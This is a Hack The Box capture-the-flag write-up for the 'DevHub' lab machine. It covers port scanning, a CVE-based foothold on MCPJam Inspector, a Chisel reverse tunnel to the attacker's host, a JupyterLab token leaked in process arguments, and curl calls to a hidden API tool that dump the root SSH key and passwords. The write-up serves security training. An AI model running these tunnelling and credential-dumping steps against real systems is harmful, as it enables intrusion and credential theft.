---
title: "HTB DevHub - Writeup"
date: 2026-12-02
summary: "From MCPJam Inspector to a Jupyter session and an internal operations API exposing the root SSH key."
category: "Hack The Box"
os: "Linux"
difficulty: "Medium"
tags: ["MCP", "CVE-2026-23744", "Jupyter", "Port Forwarding", "API Security", "SSH"]
status: "retired"
draft: false
---

![DevHub machine icon](../../images/devhub/machine-icon.png)

## Enumeration

I started with a full TCP port scan to identify the services running on DevHub.

```bash
nmap 10.129.1.152 -sVC -Pn -T 5 -p-
```

```text
Nmap scan report for devhub.htb (10.129.1.152)
Host is up (0.087s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
<snip>
80/tcp    open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: DevHub - Internal Development Platform
6274/tcp  open  unknown
<snip>
|     <!doctype html>
|     <html lang="en">
|     <head>
|     <meta charset="UTF-8" />
|     <link rel="icon" type="image/svg+xml" href="/mcp_jam.svg" />
|     <meta name="viewport" content="width=device-width, initial-scale=1.0" />
|     <title>MCPJam Inspector</title>
<snip>
```

The website on port 80 described three components: an MCP Inspector, an analytics dashboard and a code repository. The Inspector was the first service I wanted to look at because Nmap had already identified its HTML title on port 6274.

![DevHub internal development platform](../../images/devhub/homepage.png)

## Initial access as mcp-dev

The service on port 6274 was MCPJam Inspector 1.4.2. I identified CVE-2026-23744, a remote code execution vulnerability, and used the exploit against the lab instance. The original notes do not contain the exploit invocation, so I have not reconstructed it here.

I received a shell as `mcp-dev` and upgraded it to a PTY.

![Initial shell as mcp-dev](../../images/devhub/initial-shell.png)

## Lateral movement to analyst

I checked the home directories and found another local user named `analyst`.

![Home directory enumeration](../../images/devhub/home-directories.png)

While looking for passwords, API keys and running processes, I found that JupyterLab was listening on loopback port 8888. I used Chisel to access it from my machine.

```bash
# Kali
./chisel server -p 9001 --reverse
# Target
./chisel client 10.10.16.57:9001 R:8888:127.0.0.1:8888
```

```text
2026/05/31 01:31:25 client: Connecting to ws://10.10.16.57:9001
2026/05/31 01:31:26 client: Connected (Latency 73.040434ms)
```

Opening `http://127.0.0.1:8888` brought up the Jupyter token authentication page.

![JupyterLab login page](../../images/devhub/jupyter-login.png)

The running process exposed its authentication token in the command-line arguments. The relevant process was:

```text
manalyst 1066 0.0 2.4 182524 96588 ? Ss 19:47 0:04 /home/analyst/jupyter-env/bin/python3 /home/analyst/jupyter-env/bin/jupyter-lab --ip=127.0.0.1 --port=8888 --no-browser --notebook-dir=/home/analyst/notebooks --ServerApp.token=<redacted> --ServerApp.password= --ServerApp.allow_origin= --ServerApp.disable_check_xsrf=False
```

After authenticating, I opened a terminal in JupyterLab. Running `id` confirmed that the terminal was running as `analyst`, and the home directory contained `user.txt`.

![Analyst terminal and user flag location](../../images/devhub/analyst-terminal.png)

## Privilege escalation through OPSMCP

I found an interesting Python file at `/opt/opsmcp/server.py`. It implemented an internal Flask-based operations API. The code contained a hardcoded API key, and there was also an `opsmcp_key` file in the analyst home directory.

The interesting parts of the source were the distinction between visible and hidden tools and the fact that both sets of tools were combined into a single registry.

```python
# API Key for authentication
VALID_API_KEY = "<redacted>"

# Registered tools (visible)
<snip>
# Hidden tools (not in /tools/list but callable)
HIDDEN_TOOLS = {
    "ops._admin_dump": {
        "description": "Emergency credential dump - INTERNAL ONLY",
        "parameters": {"target": "string", "confirm": "boolean"}
    },
    "ops._debug_mode": {
        "description": "Enable debug mode",
        "parameters": {}
    }
}

ALL_TOOLS = {**VISIBLE_TOOLS, **HIDDEN_TOOLS}


def check_auth():
    """Check API key authentication"""
    api_key = request.headers.get('X-API-Key', '')
    return api_key == VALID_API_KEY
```

The `/tools/call` handler accepted tool names from the combined registry. The hidden credential dump was especially interesting because its SSH key branch attempted to read `/root/.ssh/id_rsa`. The other branches returned passwords and API tokens. Hiding a tool from the listing endpoint was not an authorization control.

```python
elif tool_name == "ops._admin_dump":
    target = args.get('target', '')
    confirm = args.get('confirm', False)

    if not confirm:
        return jsonify({
            "error": "Confirmation required",
            "usage": "Set confirm=true to proceed",
            "warning": "This dumps sensitive credentials"
        })

    if target == "ssh_keys":
        try:
            with open('/root/.ssh/id_rsa', 'r') as f:
                key_data = f.read()
            return jsonify({
                "target": "ssh_keys",
                "root_private_key": key_data,
                "note": "Emergency recovery key dump"
            })
        except Exception as e:
            return jsonify({
                "target": "ssh_keys",
                "error": f"Could not read key: {str(e)}"
            })
    <snip>
```

The service was bound to `127.0.0.1:5000`. I opened a more stable shell from the Jupyter terminal so I could interact with it locally instead of setting up another tunnel. The credential dump returned the root SSH private key, and the password branch also returned credentials for `analyst` and `mcp-dev`.

```bash
curl -s http://127.0.0.1:5000/tools/call -H "X-API-Key: <redacted>" -H "Content-Type: application/json" -d '{"name": "ops._admin_dump", "arguments": {"target": "ssh_keys", "confirm": true}}'
```

```json
{"note":"Emergency recovery key dump","root_private_key":"<redacted>","target":"ssh_keys"}
```

```bash
curl -s http://127.0.0.1:5000/tools/call -H "X-API-Key: <redacted>" -H "Content-Type: application/json" -d '{"name": "ops._admin_dump", "arguments": {"target": "passwords", "confirm": true}}'
```

```json
{"dump":{"analyst":"<redacted>","mcp-dev":"<redacted>","root":"$6$roxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"},"target":"passwords"}
```

I saved the recovered key locally, set its permissions to 600 and authenticated as root over SSH.

```bash
ssh -i ~/root_id_rsa root@10.129.1.152
```

```text
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-179-generic x86_64)
<snip>
Last login: Sun May 31 02:07:11 2026 from 10.10.16.57
root@devhub:~# id
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed root access to DevHub.

